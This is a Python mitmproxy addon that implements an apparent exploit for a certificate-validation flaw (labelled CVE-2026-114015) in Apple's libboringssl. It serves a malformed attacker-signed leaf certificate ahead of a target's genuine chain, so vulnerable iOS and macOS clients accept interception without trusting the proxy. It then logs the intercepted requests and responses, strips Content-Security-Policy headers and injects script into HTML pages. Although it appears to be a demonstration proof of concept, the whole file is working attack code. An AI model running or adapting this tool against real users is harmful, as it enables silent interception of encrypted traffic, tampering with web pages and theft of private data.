"""mitmproxy addon for CVE-2026-114015 (Apple libboringssl malformed-leaf fail-open).

For configured target hosts, mitmproxy serves a certificate chain consisting of

    [malformed attacker leaf] + [genuine public certificate chain of the target]

and authenticates the TLS handshake with the attacker private key. Vulnerable
Apple libboringssl clients (pre-iOS/macOS 27.3.1) accept this chain without
trusting mitmproxy's CA, while mitmproxy's normal HTTP interception/forwarding
continues to work.

The addon is registered before ``TlsConfig`` in ``mitmproxy.addons`` so its
``tls_start_client`` hook can supply a custom pyOpenSSL context for target
hosts. For all other hosts, mitmproxy's regular CA-based interception is used
unchanged.
"""

from __future__ import annotations

import ipaddress
import logging
import os
import re
import tempfile
import threading
import time
from collections.abc import Sequence
from pathlib import Path
from typing import Optional

from OpenSSL import SSL

from mitmproxy import connection
from mitmproxy import ctx
from mitmproxy import exceptions
from mitmproxy import http
from mitmproxy import tls
from mitmproxy.addons import cve_2026_114015_cert as cve_cert
from mitmproxy.addons import tlsconfig as tlsconfig_addon
from mitmproxy.net import tls as net_tls
from mitmproxy.proxy import server_hooks
from mitmproxy.proxy.layers import modes

logger = logging.getLogger(__name__)

_DEFAULT_CERTS_DIR = Path(__file__).resolve().parents[3] / "certs"
_DEFAULT_CACHE_DIR = Path(
    os.environ.get(
        "CVE114015_CACHE",
        str(Path(tempfile.gettempdir()) / "cve114015_mitmproxy_cache"),
    )
)
_RELEVANT_OPTIONS = {
    "cve_hosts",
    "cve_all",
    "sslip_ip",
    "cve_connect_ip",
    "cve_chain_host",
    "cve_no_inject",
    "cve_log_file",
    "cve_attacker_key",
    "cve_intermediate_cert",
    "cve_intermediate_key",
    "cve_cache_dir",
}

# Bouncing CSS/SVG "MITM" badge (no emoji). Kept in sync with live/mitm_proxy.py.
INJECT_HTML = r"""
<div id="__cve114015_badge" style="position:fixed;left:0;top:0;z-index:2147483647;pointer-events:none;display:flex;align-items:center;gap:10px;padding:10px 16px;border-radius:999px;background:linear-gradient(135deg,#b00020,#ff3b30);color:#fff;font:700 16px -apple-system,Helvetica,Arial,sans-serif;box-shadow:0 6px 24px rgba(0,0,0,.35);border:2px solid #fff">
  <svg width="26" height="26" viewBox="0 0 32 32" aria-hidden="true"><circle cx="16" cy="16" r="14" fill="none" stroke="#fff" stroke-width="3"/><path d="M9 21V11l7 6 7-6v10" fill="none" stroke="#fff" stroke-width="3" stroke-linecap="round" stroke-linejoin="round"/></svg>
  <span>MITM</span>
</div>
<script>(function(){
  if (window.__cve114015_badge_running) return;
  window.__cve114015_badge_running = true;
  function start(){
    var d = document.getElementById('__cve114015_badge');
    if (!d) return;
    d.style.position = 'fixed';
    var x = 20, y = 20, vx = 3.2, vy = 2.4;
    function step(){
      var w = d.offsetWidth || 130, h = d.offsetHeight || 48;
      var maxX = Math.max(0, window.innerWidth - w - 8);
      var maxY = Math.max(0, window.innerHeight - h - 8);
      x += vx; y += vy;
      if (x <= 8) { x = 8; vx = Math.abs(vx); }
      if (y <= 8) { y = 8; vy = Math.abs(vy); }
      if (x >= maxX) { x = maxX; vx = -Math.abs(vx); }
      if (y >= maxY) { y = maxY; vy = -Math.abs(vy); }
      d.style.transform = 'translate(' + x + 'px,' + y + 'px)';
      requestAnimationFrame(step);
    }
    requestAnimationFrame(step);
  }
  if (document.readyState === 'loading') document.addEventListener('DOMContentLoaded', start);
  else start();
})();</script>
"""


def inject_badge(text: str) -> str:
    """Insert the MITM badge before ``</body>`` or append it to the document."""
    if re.search(r"</body\s*>", text, re.I):
        return re.sub(r"</body\s*>", INJECT_HTML + "\n</body>", text, count=1, flags=re.I)
    return text + INJECT_HTML


def _normalize_host(host: str | None) -> str:
    if not host:
        return ""
    return host.strip().lower().rstrip(".")


class Cve2026114015:
    """mitmproxy addon implementing the CVE-2026-114015 certificate trick."""

    def __init__(self) -> None:
        self.hosts: set[str] = set()
        self.wildcards: list[str] = []
        self.cve_all: bool = False
        self.sslip_hosts: set[str] = set()
        self.connect_ips: dict[str, str] = {}
        self.chain_sources: dict[str, str] = {}
        self.no_inject: bool = False
        self.log_file: str | None = None
        self._mitm_conns: dict[str, str] = {}
        self._context_keys: dict[tuple[str, str], SSL.Context] = {}
        self._log_lock = threading.Lock()
        self._last_log_error: float = 0.0

    # ------------------------------------------------------------------ options
    def load(self, loader) -> None:
        loader.add_option(
            "cve_hosts",
            Sequence[str],
            [],
            "Target hosts to intercept with the CVE-2026-114015 malformed-leaf + "
            "genuine-chain certificate trick. Supports exact names and '*.example.com' "
            "wildcards. May be passed multiple times.",
        )
        loader.add_option(
            "cve_all",
            bool,
            False,
            "Apply the CVE-2026-114015 malformed-leaf certificate chain to all HTTPS hosts.",
        )
        loader.add_option(
            "sslip_ip",
            Sequence[str],
            [],
            "IPv4 address(es) for which '<ip-dashed>.sslip.io' is added as a CVE target "
            "and forced upstream connect IP (SNI remains the sslip.io hostname). "
            "May be passed multiple times.",
        )
        loader.add_option(
            "cve_connect_ip",
            Sequence[str],
            [],
            "HOST=IP mappings that force mitmproxy's upstream TCP connection to IP while "
            "keeping SNI/hostname verification as HOST. Mapped hosts are also added as "
            "CVE-2026-114015 targets. May be passed multiple times.",
        )
        loader.add_option(
            "cve_chain_host",
            Sequence[str],
            [],
            "TARGET=SOURCE mappings: fetch the genuine certificate chain for TARGET from "
            "SOURCE (useful for wildcard chains). May be passed multiple times.",
        )
        loader.add_option(
            "cve_no_inject",
            bool,
            False,
            "Do not inject the bouncing CSS/SVG MITM badge into HTML responses on "
            "CVE-2026-114015 intercepted connections (MITM traffic is still logged).",
        )
        loader.add_option(
            "cve_log_file",
            Optional[str],
            None,
            "Optional file to append CVE-2026-114015 MITM log lines to (in addition to "
            "mitmproxy's normal log).",
        )
        loader.add_option(
            "cve_attacker_key",
            str,
            str(_DEFAULT_CERTS_DIR / "attacker.key"),
            "Private key matching the malformed leaf public key.",
        )
        loader.add_option(
            "cve_intermediate_cert",
            str,
            str(_DEFAULT_CERTS_DIR / "intermediate.pem"),
            "Local intermediate CA certificate used to sign malformed leaf certs.",
        )
        loader.add_option(
            "cve_intermediate_key",
            str,
            str(_DEFAULT_CERTS_DIR / "intermediate.key"),
            "Local intermediate CA private key used to sign malformed leaf certs.",
        )
        loader.add_option(
            "cve_cache_dir",
            str,
            str(_DEFAULT_CACHE_DIR),
            "Cache directory for generated malformed leaves and fetched genuine chains.",
        )
        # Newly registered addons do not receive ConfigureHook for options they
        # just added themselves, so initialize from current option values here.
        self.configure(set(_RELEVANT_OPTIONS))

    def running(self) -> None:
        # Pick up any deferred/config-file options applied after load().
        self.configure(set(_RELEVANT_OPTIONS))

    def configure(self, updated: set[str]) -> None:
        if not (updated & _RELEVANT_OPTIONS):
            return

        hosts: set[str] = set()
        wildcards: list[str] = []
        for raw in ctx.options.cve_hosts:
            h = _normalize_host(raw)
            if not h:
                continue
            if h.startswith("*."):
                suffix = h[2:]
                if suffix:
                    wildcards.append(suffix)
            elif h == "*":
                hosts.add("*")
            else:
                hosts.add(h)

        sslip_hosts: set[str] = set()
        connect_ips: dict[str, str] = {}
        for raw in ctx.options.sslip_ip:
            try:
                ip = str(ipaddress.IPv4Address(raw.strip()))
            except ValueError as e:
                raise exceptions.OptionsError(
                    f"Invalid --sslip-ip value {raw!r}: {e}"
                ) from e
            host = cve_cert.sslip_host_for_ip(ip)
            sslip_hosts.add(host)
            hosts.add(host)
            connect_ips[host] = ip

        for raw in ctx.options.cve_connect_ip:
            spec = raw.strip()
            if "=" not in spec:
                raise exceptions.OptionsError(
                    f"Invalid --cve-connect-ip value {raw!r}: expected HOST=IP"
                )
            host_part, ip_part = spec.split("=", 1)
            host = _normalize_host(host_part)
            try:
                ip = str(ipaddress.ip_address(ip_part.strip()))
            except ValueError as e:
                raise exceptions.OptionsError(
                    f"Invalid IP in --cve-connect-ip value {raw!r}: {e}"
                ) from e
            if not host:
                raise exceptions.OptionsError(
                    f"Invalid --cve-connect-ip value {raw!r}: empty host"
                )
            connect_ips[host] = ip
            hosts.add(host)

        chain_sources: dict[str, str] = {}
        for raw in ctx.options.cve_chain_host:
            spec = raw.strip()
            if "=" not in spec:
                raise exceptions.OptionsError(
                    f"Invalid --cve-chain-host value {raw!r}: expected TARGET=SOURCE"
                )
            target, source = spec.split("=", 1)
            target_n = _normalize_host(target)
            source_n = _normalize_host(source)
            if not target_n or not source_n:
                raise exceptions.OptionsError(
                    f"Invalid --cve-chain-host value {raw!r}: expected TARGET=SOURCE"
                )
            chain_sources[target_n] = source_n

        self.hosts = hosts
        self.wildcards = wildcards
        self.cve_all = bool(ctx.options.cve_all)
        self.sslip_hosts = sslip_hosts
        self.connect_ips = connect_ips
        self.chain_sources = chain_sources
        self.no_inject = bool(ctx.options.cve_no_inject)
        self.log_file = ctx.options.cve_log_file
        # Options affecting TLS contexts may have changed.
        self._context_keys.clear()

    # ------------------------------------------------------------------ helpers
    def _log(self, msg: str) -> None:
        line = f"{time.strftime('%Y-%m-%d %H:%M:%S')} {msg}"
        logger.info(line)
        if self.log_file:
            try:
                path = Path(os.path.expanduser(self.log_file))
                path.parent.mkdir(parents=True, exist_ok=True)
                with self._log_lock:
                    with path.open("a", encoding="utf-8") as f:
                        f.write(line + "\n")
            except OSError as e:
                now = time.time()
                if now - self._last_log_error > 30:
                    self._last_log_error = now
                    logger.warning(f"Could not write cve_log_file {self.log_file!r}: {e}")

    def _is_target(self, host: str) -> bool:
        h = _normalize_host(host)
        if not h:
            return False
        if self.cve_all or "*" in self.hosts or h in self.hosts:
            return True
        return any(h.endswith("." + suffix) and h != suffix for suffix in self.wildcards)

    def _host_for_client(self, tls_start: tls.TlsData) -> str:
        client = tls_start.conn
        context = tls_start.context
        candidates = [
            getattr(client, "sni", None),
            context.client.sni,
            context.server.sni,
            context.server.address[0] if context.server.address else None,
        ]
        for c in candidates:
            if c:
                return _normalize_host(c)
        return ""

    def _certs_config(self) -> dict[str, Path | str]:
        return {
            "attacker_key": Path(ctx.options.cve_attacker_key).expanduser(),
            "intermediate_cert": Path(ctx.options.cve_intermediate_cert).expanduser(),
            "intermediate_key": Path(ctx.options.cve_intermediate_key).expanduser(),
            "cache_dir": Path(ctx.options.cve_cache_dir).expanduser(),
        }

    # -------------------------------------------------------------------- hooks
    def tls_clienthello(self, tls_clienthello: tls.ClientHelloData) -> None:
        context = tls_clienthello.context
        candidates = [
            tls_clienthello.client_hello.sni,
            context.server.sni,
            context.server.address[0] if context.server.address else None,
        ]
        host = next((_normalize_host(c) for c in candidates if c), "")
        if host and self._is_target(host):
            self._log(f"MITM_TARGET host={host}")

    def server_connect(self, data: server_hooks.ServerConnectionHookData) -> None:
        """Rewrite upstream TCP destination for sslip.io / HOST=IP mappings."""
        server = data.server
        if not server.address:
            return
        original_host = _normalize_host(server.address[0])
        sni_host = _normalize_host(server.sni)
        host = original_host if original_host in self.connect_ips else sni_host
        ip = self.connect_ips.get(host)
        if not ip:
            return
        if server.address[0] == ip and server.sni:
            return
        port = server.address[1]
        if not server.sni:
            server.sni = host
        server.address = (ip, port)
        self._log(f"UPSTREAM_ROUTE host={host} connect_ip={ip} port={port}")

    def _build_ssl_context(self, host: str, chain_file: Path) -> SSL.Context:
        if ctx.options.ciphers_client:
            cipher_list = tuple(ctx.options.ciphers_client.split(":"))
        else:
            cipher_list = tuple(
                tlsconfig_addon._default_ciphers(
                    net_tls.Version[ctx.options.tls_version_client_min]
                )
            )
        ssl_ctx = net_tls._create_ssl_context(
            method=net_tls.Method.TLS_SERVER_METHOD,
            min_version=net_tls.Version[ctx.options.tls_version_client_min],
            max_version=net_tls.Version[ctx.options.tls_version_client_max],
            cipher_list=cipher_list,
            ecdh_curve=net_tls.get_curve(ctx.options.tls_ecdh_curve_client),
        )
        if ctx.options.request_client_cert:
            ssl_ctx.set_verify(net_tls.Verify.VERIFY_PEER.value, net_tls.accept_all)
        else:
            ssl_ctx.set_verify(net_tls.Verify.VERIFY_NONE.value, None)
        ssl_ctx.set_alpn_select_callback(tlsconfig_addon.alpn_select_callback)

        # Share mitmproxy's pre-generated DH parameters when available.
        try:
            master = getattr(ctx, "master", None)
            tlsconfig = master.addons.get("tlsconfig") if master is not None else None
            dhparams = getattr(getattr(tlsconfig, "certstore", None), "dhparams", None)
            if dhparams:
                res = SSL._lib.SSL_CTX_set_tmp_dh(ssl_ctx._context, dhparams)  # type: ignore
                SSL._openssl_assert(res == 1)  # type: ignore
        except Exception as e:  # pragma: no cover - non-fatal compatibility fallback
            logger.debug(f"Could not attach DH params to CVE TLS context: {e!r}")

        # Load [malformed leaf] + [genuine chain] directly with OpenSSL instead of
        # cryptography's X.509 parser (which rejects the corrupted validity times).
        ssl_ctx.use_certificate_chain_file(str(chain_file))
        ssl_ctx.use_privatekey_file(str(Path(ctx.options.cve_attacker_key).expanduser()))
        return ssl_ctx

    def tls_start_client(self, tls_start: tls.TlsData) -> None:
        if tls_start.ssl_conn is not None:
            return
        if tls_start.is_dtls:
            return
        host = self._host_for_client(tls_start)
        if not host or not self._is_target(host):
            return

        cfg = self._certs_config()
        connect_ip = self.connect_ips.get(host)
        chain_source = self.chain_sources.get(host)
        server_address = tls_start.context.server.address
        port = server_address[1] if server_address else 443
        try:
            chain_file = cve_cert.ensure_chain_file(
                host,
                attacker_key=cfg["attacker_key"],  # type: ignore[arg-type]
                intermediate_cert=cfg["intermediate_cert"],  # type: ignore[arg-type]
                intermediate_key=cfg["intermediate_key"],  # type: ignore[arg-type]
                cache_dir=cfg["cache_dir"],  # type: ignore[arg-type]
                connect_ip=connect_ip,
                chain_source=chain_source,
                port=port,
            )
        except Exception as e:
            self._log(
                f"MITM_SETUP_FAIL host={host} err={e!r} -> falling back to mitmproxy CA"
            )
            return

        try:
            context_key = (host, str(chain_file))
            ssl_ctx = self._context_keys.get(context_key)
            if ssl_ctx is None:
                ssl_ctx = self._build_ssl_context(host, chain_file)
                self._context_keys[context_key] = ssl_ctx
            ssl_conn = SSL.Connection(ssl_ctx)
        except Exception as e:
            self._log(
                f"MITM_CONTEXT_FAIL host={host} err={e!r} -> falling back to mitmproxy CA"
            )
            return

        client = tls_start.conn
        server = tls_start.context.server
        # Mirror TlsConfig's ALPN handling.
        if len(tls_start.context.layers) == 2 and isinstance(
            tls_start.context.layers[0], modes.HttpProxy
        ):
            client_alpn: bytes | None = b"http/1.1"
        else:
            client_alpn = client.alpn
        ssl_conn.set_app_data(
            tlsconfig_addon.AppData(
                client_alpn=client_alpn,
                server_alpn=server.alpn,
                http2=ctx.options.http2,
            )
        )
        ssl_conn.set_accept_state()
        tls_start.ssl_conn = ssl_conn
        self._mitm_conns[client.id] = host
        self._log(f"MITM_TLS_START host={host} chain={chain_file}")

    def tls_established_client(self, tls_start: tls.TlsData) -> None:
        host = self._mitm_conns.get(tls_start.conn.id)
        if not host:
            return
        ssl_conn = tls_start.ssl_conn
        version = cipher = "?"
        if ssl_conn is not None:
            try:
                version = ssl_conn.get_protocol_version_name()
            except Exception:
                pass
            try:
                cipher = ssl_conn.get_cipher_name()
            except Exception:
                pass
        client = tls_start.conn
        peer = client.peername[0] if client.peername else "?"
        self._log(
            f"MITM_TLS_OK host={host} client={peer} version={version} cipher={cipher}"
        )

    def tls_failed_client(self, tls_start: tls.TlsData) -> None:
        host = self._mitm_conns.pop(tls_start.conn.id, None)
        if not host:
            return
        self._log(
            f"MITM_TLS_FAIL host={host} err={getattr(tls_start.conn, 'error', None)!r}"
        )

    def client_disconnected(self, client: connection.Client) -> None:
        self._mitm_conns.pop(client.id, None)

    def request(self, flow: http.HTTPFlow) -> None:
        host = self._mitm_conns.get(flow.client_conn.id)
        if not host:
            return
        flow.metadata["cve_2026_114015_mitm"] = True
        flow.metadata["cve_2026_114015_host"] = host
        ua = flow.request.headers.get("user-agent", "")
        self._log(
            f"MITM_REQ host={host} method={flow.request.method} "
            f"path={flow.request.path[:200]} len={len(flow.request.raw_content or b'')} "
            f"ua={ua[:120]}"
        )

    def response(self, flow: http.HTTPFlow) -> None:
        host = self._mitm_conns.get(flow.client_conn.id)
        if not host or flow.response is None:
            return
        resp = flow.response
        ctype = resp.headers.get("content-type", "")
        raw_len = len(resp.raw_content or b"")
        self._log(
            f"MITM_RESP host={host} method={flow.request.method} "
            f"path={flow.request.path[:200]} status={resp.status_code} "
            f"type={ctype[:100]} bytes={raw_len}"
        )
        if self.no_inject:
            return
        if "text/html" not in ctype.lower() and "application/xhtml" not in ctype.lower():
            return
        if not (200 <= resp.status_code < 400):
            return
        if resp.raw_content is None:
            return
        try:
            text = resp.get_text(strict=True)
        except (ValueError, UnicodeError):
            return
        if text is None:
            return
        injected = inject_badge(text)
        try:
            resp.text = injected
        except (ValueError, UnicodeError) as e:
            self._log(f"MITM_INJECT_FAIL host={host} err={e!r}")
            return
        # Allow the inline badge script/style to run.
        resp.headers.pop("content-security-policy", None)
        resp.headers.pop("content-security-policy-report-only", None)
        self._log(
            f"MITM_INJECT host={host} path={flow.request.path[:200]} "
            f"bytes={len(resp.raw_content or b'')}"
        )
